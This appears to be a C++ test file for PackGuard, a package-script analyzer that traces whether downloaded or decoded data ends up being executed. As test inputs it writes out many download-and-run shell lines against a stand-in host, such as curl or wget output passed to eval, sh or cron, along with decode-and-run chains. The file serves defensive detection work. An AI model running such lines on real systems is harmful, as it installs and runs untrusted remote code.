// SPDX-License-Identifier: GPL-3.0-or-later
// Copyright (C) 2026 PackGuard Contributors
//
// Where the data of a script goes (1.0.4, shell_flow.hpp): every usual way to
// download or decode code and run it is critical, and downloads that are only
// data are not.

#include <algorithm>
#include <string>
#include <string_view>
#include <vector>

#include <catch2/catch_test_macros.hpp>

#include <packguard/analyzers/shell_flow.hpp>

#include "download_forms.hpp"
#include "script_test_support.hpp"
#include "test_support.hpp"

using namespace packguard;
using namespace packguard::analyzers;
using shell::DataSource;
using shell::Use;

namespace {

constexpr std::string_view kNetwork = "AST-NET-001";
constexpr std::string_view kDecode = "AST-OBF-001";

shell::ScriptModel model_of(std::string_view script) {
  auto parsed = test::bash_parser().parse(script);
  REQUIRE(parsed.has_value());
  auto model =
      shell::build_model(*parsed, shell::ScriptKind::DebianMaintainer, test::bash_parser(), {});
  REQUIRE(model.has_value());
  return std::move(*model);
}

// follow_data() for every network command of a script.
std::vector<std::optional<shell::Execution>> executions(const shell::ScriptModel& m,
                                                        const shell::FlowOptions& options = {}) {
  std::vector<DataSource> sources;
  for (std::uint32_t i = 0; i < m.commands.size(); ++i) {
    if (shell::brings_data(m.commands[i])) {
      sources.push_back(DataSource{i, shell::kNone});
    }
  }
  const shell::DataFlows flows = shell::follow_data(m, sources, options);
  CHECK(flows.complete);
  return flows.executed;
}

}  // namespace

TEST_CASE("Downloads are followed to the command that runs them", "[flow]") {
  for (const test::Form& form : test::kDownloadsRun) {
    INFO(form.name << "\n" << form.script);
    const auto run = test::analyze_script(form.script);
    INFO(run.dump());
    CHECK(run.analyzed());
    CHECK(run.severity(kNetwork) == Severity::Critical);
  }
}

TEST_CASE("Encoded data is followed to the command that runs it", "[flow]") {
  for (const test::Form& form : test::kDecodedRun) {
    INFO(form.name << "\n" << form.script);
    const auto run = test::analyze_script(form.script);
    INFO(run.dump());
    CHECK(run.severity(kDecode) == Severity::Critical);
  }
  // Programs that write the decoded data to a file by themselves.
  for (const char* script : {"openssl enc -d -base64 -in /usr/share/t/x -out /tmp/x\nsh /tmp/x\n",
                             "xxd -r -p /usr/share/t/x /tmp/x\nsh /tmp/x\n",
                             "uudecode -o /tmp/x /usr/share/t/x\n. /tmp/x\n",
                             "gpg --batch -d -o /tmp/x /usr/share/t/x\nsh /tmp/x\n",
                             "cp /usr/share/t/x /tmp/x.gz\ngunzip /tmp/x.gz\nsh /tmp/x\n",
                             "unzstd /tmp/x.zst -o /tmp/y\nsh /tmp/y\n"}) {
    INFO(script);
    CHECK(test::analyze_script(script).severity(kDecode) == Severity::Critical);
  }
  CHECK_FALSE(test::analyze_script("gunzip /tmp/x.gz\nsh /tmp/y\n").has(kDecode));
  // Scripts that run after the installation unpack backups, logs and boot
  // images: there, a compressor counts when it unpacks a file of the package.
  const std::string unpack = "x=$(zcat /usr/share/t/run.gz)\neval \"$x\"\n";
  CHECK(test::analyze_script(unpack).severity(kDecode) == Severity::Critical);
  test::ScriptOptions options;
  options.system_runs = [](std::string_view) { return false; };
  CHECK_FALSE(test::analyze_script(unpack, options).has(kDecode));
  options.shipped = {"/usr/share/t/run.gz"};
  CHECK(test::analyze_script(unpack, options).severity(kDecode) == Severity::Critical);
}

TEST_CASE("Downloads that are only data are not executed", "[flow][negative]") {
  for (const test::Form& form : test::kDownloadsUsed) {
    INFO(form.name << "\n" << form.script);
    const auto run = test::analyze_script(form.script);
    INFO(run.dump());
    CHECK(run.analyzed());
    CHECK(run.severity(kNetwork) != Severity::Critical);
    CHECK_FALSE(run.has(kDecode));
  }
  // What becomes a program or a job is left to the rules for install scripts,
  // unless the caller knows what the system runs.
  for (const test::Form& form : test::kDownloadsInstalled) {
    INFO(form.name << "\n" << form.script);
    CHECK(test::analyze_script(form.script).severity(kNetwork) == Severity::High);
    test::ScriptOptions options;
    options.system_runs = [](std::string_view path) {
      return path.starts_with("/etc/cron.d/") || path.starts_with("/etc/systemd/system/");
    };
    CHECK(test::analyze_script(form.script, options).severity(kNetwork) == Severity::Critical);
  }
}

TEST_CASE("What is sent to /dev/null goes nowhere", "[flow][calibration]") {
  // mariadbd-safe looks for a server that answers, and evaluates its options.
  const std::string probe =
      "run() { local cmd=\"$1\"; eval \"$cmd\"; }\n"
      "pick() { for u in $1; do nc -z \"${u%:*}\" \"${u#*:}\" >/dev/null && break; done; echo "
      "\"$u\"; }\n"
      "run \"exampled --cluster=$(pick \"$urls\")\"\n";
  CHECK(test::analyze_script(probe).severity(kNetwork) != Severity::Critical);
  for (const char* script : {"x=$(curl -s http://e.invalid/x >/dev/null)\neval \"$x\"\n",
                             "x=$(curl -s http://e.invalid/x >/dev/null 2>&1)\neval \"$x\"\n",
                             "x=$(curl -s http://e.invalid/x >/tmp/a >/dev/null)\neval \"$x\"\n"}) {
    INFO(script);
    CHECK(test::analyze_script(script).severity(kNetwork) != Severity::Critical);
  }
  // The same words, but the data arrives.
  for (const char* script :
       {"x=$(curl -s -o /dev/stderr http://e.invalid/x 2>&1 >/dev/null)\neval \"$x\"\n",
        "x=$( { curl -s http://e.invalid/x >&2; } 2>&1 >/dev/null )\neval \"$x\"\n",
        "x=$(curl -s http://e.invalid/x 2>/dev/null)\neval \"$x\"\n",
        "curl -s http://e.invalid/x | tee /tmp/a >/dev/null\nsh /tmp/a\n",
        "curl -s http://e.invalid/x >/dev/null >/tmp/a\nsh /tmp/a\n",
        "run() { \"$@\" >/dev/null 2>&1; }\nrun curl -s -o /tmp/a http://e.invalid/x\nsh "
        "/tmp/a\n"}) {
    INFO(script);
    CHECK(test::analyze_script(script).severity(kNetwork) == Severity::Critical);
  }
}

TEST_CASE("A flow names the command, the file and the use", "[flow]") {
  {
    const auto m = model_of("x=$(curl -s http://e.invalid/p)\nlogger \"$x\"\nbash -ec \"$x\"\n");
    const auto e = executions(m);
    REQUIRE(e.size() == 1);
    REQUIRE(e[0].has_value());
    CHECK(m.commands[e[0]->command].base == "bash");
    CHECK(e[0]->use == Use::Runs);
    CHECK(e[0]->shell);
    CHECK(e[0]->file.empty());
  }
  {
    const auto e = executions(model_of("curl -so /tmp/x http://e.invalid/p; python3 /tmp/x\n"));
    REQUIRE(e[0].has_value());
    CHECK_FALSE(e[0]->shell);
    CHECK(e[0]->file == "/tmp/x");
  }
  // One of two downloads.
  {
    const auto e =
        executions(model_of("curl -so /tmp/a http://e.invalid/a\n"
                            "curl -so /tmp/b http://e.invalid/b\nsh /tmp/b\n"));
    REQUIRE(e.size() == 2);
    CHECK_FALSE(e[0].has_value());
    CHECK(e[1].has_value());
  }
  shell::FlowOptions options;
  options.system_runs = [](std::string_view path) { return path == "/etc/cron.d/t"; };
  {
    const auto e = executions(model_of("curl -so /etc/cron.d/t http://e.invalid/p\n"), options);
    REQUIRE(e[0].has_value());
    CHECK(e[0]->use == Use::SystemRuns);
    CHECK(e[0]->command == shell::kNone);
  }
  {
    const auto e =
        executions(model_of("curl -so /srv/x http://e.invalid/p; chmod a+x /srv/x\n"), options);
    REQUIRE(e[0].has_value());
    CHECK(e[0]->use == Use::MakesExecutable);
  }
  // Running it says more than making it executable.
  {
    const auto e = executions(
        model_of("curl -so /srv/x http://e.invalid/p; chmod +x /srv/x; /srv/x\n"), options);
    REQUIRE(e[0].has_value());
    CHECK(e[0]->use == Use::Runs);
  }
  // Modes that make no program.
  for (const char* mode : {"644", "0640", "a+r", "u=rw"}) {
    INFO(mode);
    CHECK_FALSE(executions(model_of("curl -so /srv/x http://e.invalid/p; chmod " +
                                    std::string(mode) + " /srv/x\n"),
                           options)[0]
                    .has_value());
  }
}

TEST_CASE("Where a downloader stores its data", "[flow]") {
  // {download, script that runs it}
  for (const auto& [download, file] : std::vector<std::pair<const char*, const char*>>{
           {"curl -o /tmp/x URL", "/tmp/x"},
           {"curl -o/tmp/x URL", "/tmp/x"},
           {"curl -fsSLo /tmp/x URL", "/tmp/x"},
           {"curl --output=/tmp/x URL", "/tmp/x"},
           {"curl --output-dir /tmp -O URL/run.sh", "/tmp/run.sh"},
           {"curl -H 'A: b' -d o=1 -O URL/run.sh", "./run.sh"},
           {"wget -O /tmp/x URL", "/tmp/x"},
           {"wget -qO/tmp/x URL", "/tmp/x"},
           {"wget --directory-prefix=/tmp URL/run.sh?a=1", "/tmp/run.sh"},
           {"wget URL/run.sh", "run.sh"},
           {"wget \"URL/$name\"", "$name"},
           {"aria2c -d /tmp -o x URL", "/tmp/x"},
           {"aria2c URL/run.sh", "run.sh"},
           {"lwp-download URL /tmp/x", "/tmp/x"},
           {"scp h:x /tmp/", "/tmp/x"},
           {"git clone -b main https://e.invalid/t.git", "t/run"},
           {"git -C /srv clone https://e.invalid/t /srv/t", "/srv/t/run"},
           {"svn checkout https://e.invalid/t /srv/t", "/srv/t/run"},
           {"busybox wget -O /bin/x URL", "/usr/bin/x"},
           {"\"$FETCH\" -o /tmp/x URL", "/tmp/x"},
       }) {
    std::string script = std::string(download) + "\nsh " + file + "\n";
    for (std::size_t at = script.find("URL"); at != std::string::npos; at = script.find("URL")) {
      script.replace(at, 3, "http://e.invalid");
    }
    INFO(script);
    const auto e = executions(model_of(script));
    REQUIRE(e.size() == 1);
    CHECK(e[0].has_value());
  }
  // Another file, or no download at all.
  for (const char* script : {"curl -o /tmp/x http://e.invalid/p\nsh /tmp/y\n",
                             "curl -D /tmp/x -o /tmp/y http://e.invalid/p\nsh /tmp/x\n",
                             "wget -o /tmp/log -O /tmp/x http://e.invalid/p\nsh /tmp/log\n"}) {
    INFO(script);
    CHECK_FALSE(executions(model_of(script))[0].has_value());
  }
  CHECK(executions(model_of("git clone /srv/a.git b; git status; git commit -m clone\n")).empty());
}

TEST_CASE("Values of a computed name are not mixed up", "[flow][negative]") {
  // Two temporary files are two files, whatever mktemp prints.
  CHECK_FALSE(
      executions(model_of("a=$(mktemp); b=$(mktemp); curl -so \"$a\" http://e.invalid/p\n"
                          "sh \"$b\"\n"))[0]
          .has_value());
  // $1 is the argument of the function around it.
  CHECK_FALSE(
      executions(model_of("f() { curl -so \"$1\" http://e.invalid/p; }\n"
                          "g() { sh \"$1\"; }\nf /tmp/a\ng /tmp/b\n"))[0]
          .has_value());
  // A checksum or an exit status says something about the data; it is not it.
  CHECK_FALSE(executions(model_of("x=$(curl -s http://e.invalid/p | sha256sum)\neval \"$x\"\n"))[0]
                  .has_value());
  // What a substitution inside a function prints is not printed by it.
  CHECK_FALSE(
      executions(model_of("f() { x=$(curl -s http://e.invalid/p); echo done; }\nf | sh\n"))[0]
          .has_value());
}

TEST_CASE("Pipelines inside pipelines keep their order", "[flow][model]") {
  const auto m = model_of("{ a | b; } | { c; d | e; } | f\n");
  const auto command = [&](std::string_view name) -> const shell::Command& {
    return *std::find_if(m.commands.begin(), m.commands.end(),
                         [&](const shell::Command& c) { return c.base == name; });
  };
  const auto names = [&](const std::vector<std::uint32_t>& commands) {
    std::string out;
    for (const std::uint32_t c : commands) {
      out += m.commands[c].base;
    }
    std::sort(out.begin(), out.end());
    return out;
  };
  CHECK(names(shell::feeding_commands(m, command("a"))).empty());
  CHECK(names(shell::feeding_commands(m, command("b"))) == "a");
  CHECK(names(shell::feeding_commands(m, command("c"))) == "ab");
  CHECK(names(shell::feeding_commands(m, command("e"))) == "abd");
  CHECK(names(shell::feeding_commands(m, command("f"))) == "abcde");
  CHECK(names(shell::previous_stage(m, command("d"))) == "ab");
  CHECK(names(shell::previous_stage(m, command("f"))) == "cde");
  CHECK(names(shell::fed_commands(m, command("a"))) == "bcdef");
  CHECK(names(shell::fed_commands(m, command("d"))) == "ef");
  CHECK(names(shell::fed_commands(m, command("f"))).empty());
}

TEST_CASE("Following data is bounded, and says when it gave up", "[flow][limits]") {
  // A chain against the order of the text takes one round per link.
  std::string chain = "sh /tmp/v500\n";
  for (int i = 500; i > 0; --i) {
    chain += "cp /tmp/v" + std::to_string(i - 1) + " /tmp/v" + std::to_string(i) + "\n";
  }
  chain += "curl -so /tmp/v0 http://e.invalid/p\n";
  const auto m = model_of(chain);
  std::vector<DataSource> sources;
  for (std::uint32_t i = 0; i < m.commands.size(); ++i) {
    if (m.commands[i].base == "curl") {
      sources.push_back(DataSource{i, shell::kNone});
    }
  }
  CHECK_FALSE(shell::follow_data(m, sources).complete);
  const auto run = test::analyze_script(chain);
  CHECK(run.severity(kNetwork) == Severity::Critical);
  CHECK(run.first(kNetwork)->evidence.find("too complex") != std::string::npos);

  // Many sources, files and functions stay cheap.
  std::string wide;
  for (int i = 0; i < 4000; ++i) {
    const std::string n = std::to_string(i);
    wide +=
        "f" + n + "() { curl -so \"$1\" http://e.invalid/" + n + "; cat \"$2\" | tee \"$3\"; }\n";
    wide += "f" + n + " /tmp/" + n + " /tmp/a /tmp/b\n";
  }
  wide += "sh /tmp/3999\n";
  const test::CpuTime used;
  CHECK(test::analyze_script(wide).severity(kNetwork) == Severity::Critical);
  CHECK(used.seconds() < 60.0);
}
